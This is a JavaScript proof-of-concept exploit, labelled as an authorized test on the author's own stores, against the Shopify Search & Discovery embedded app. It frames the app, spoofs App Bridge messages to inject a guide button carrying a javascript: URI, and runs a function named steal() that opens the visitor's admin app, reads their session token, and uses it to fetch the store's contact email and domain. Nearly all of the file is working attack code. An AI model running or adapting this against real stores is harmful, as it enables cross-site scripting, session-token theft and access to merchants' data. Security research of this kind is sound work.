/* Authorized security test, our own development stores only. Holds no secrets.
   #m=alert|run|control & t=ATTACKER_APP_TOKEN. Frames Search & Discovery with host = this storefront and sends it one "setup guide". */
var d0=document.getElementById('zq2229');
d0.innerHTML='<p>Security test page of our own development store.</p><pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'alert', L=document.getElementById('zqlog');
  function log(x){L.textContent+=x+'\n';}
  var O='https://search-and-discovery.shopifyapps.com';
  /* Runs in the app origin after the click. Opens the visitor's own app and uses that window's App Bridge. */
  function steal(){
    function say(x){parent.postMessage({zq:1,text:x},'*');}
    say('script runs on '+document.domain+' in the attacker\'s frame, shop='+new URLSearchParams(location.search).get('shop'));
    var w=window.open('https://admin.shopify.com/apps/search-and-discovery','zqvictim'), n=0;
    if(!w) say('window.open was blocked');
    var i=setInterval(function(){ n++; var k,f;
      try{ for(k=0;k<w.length;k++){ try{ f=w[k]; if(f.location.origin===location.origin&&f.shopify&&f.shopify.idToken){ clearInterval(i);
        var s=new URLSearchParams(f.location.search).get('shop');
        f.shopify.idToken().then(function(t){ var c=JSON.parse(atob(t.split('.')[1].replace(/-/g,'+').replace(/_/g,'/')));
          say('read from the visitor\'s own window: shop='+s+'\n  fresh app token for '+c.dest+' user '+c.sub+'\n  token='+t);
          return fetch('/.data',{headers:{Authorization:'Bearer '+t}}).then(function(r){return r.text().then(function(x){
            var e=x.match(/"contactEmail","([^"]+)"/), h=x.match(/"myshopifyDomain","([^"]+)"/);
            say('  GET /.data with that token: '+r.status+'\n  contactEmail='+(e&&e[1])+'\n  myshopifyDomain='+(h&&h[1])); });}); })
          .catch(function(e){say('error '+e);}); return; } }catch(e){} } }catch(e){}
      if(n>80){clearInterval(i);say('nothing found, frames='+(w&&w.length));} },500);
  }
  var url=m==='control'?'/filters':m==='run'?'javascript:void(eval(self.name))':'javascript:void(alert(document.domain))';
  var guide={props:{id:'g',title:'Get started',description:'Finish setting up your store',categories:[{id:'c',title:'c',tasks:[{id:'t1',title:'Continue',message:'Continue to the next step.',completed:false,image:''}]}]},
    actionRenderer:{buttons:[{id:'t1',buttons:[{id:'b',rawId:'b',text:'Continue',url:url}]}],onActionClick:{'_@f':'oac'}}};
  var f=document.createElement('iframe'); f.style.cssText='width:100%;height:300px'; f.name='('+steal+')()';
  f.src=O+'/?embedded=1&shop='+location.host+'&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&id_token='+p.get('t');
  var done=0;
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    if(d.type==='internal::guides::ready'&&!done){ done=1; log('app asks this page for guides');
      var ch=new MessageChannel(), P=ch.port1;
      P.onmessage=function(ev){ var x=ev.data;
        if(x[0]===0&&x[1][1]==='getApi') P.postMessage([1,[x[1][0],undefined,{subscribe:{'_@f':'sub'},unsubscribe:{'_@f':'unsub'}}]]);
        else if(x[0]===5){ P.postMessage([6,[x[1][0],undefined,undefined]]);
          if(x[1][1]==='sub'){ log('guide sent, button address: '+url); P.postMessage([5,['zqcall',x[1][2][0]['_@f'],[[guide]]]]); } } };
      e.source.postMessage({type:'internal::guides::init',port:ch.port2},O,[ch.port2]); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST')
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O); });
  d0.insertBefore(f,d0.firstChild);
})();
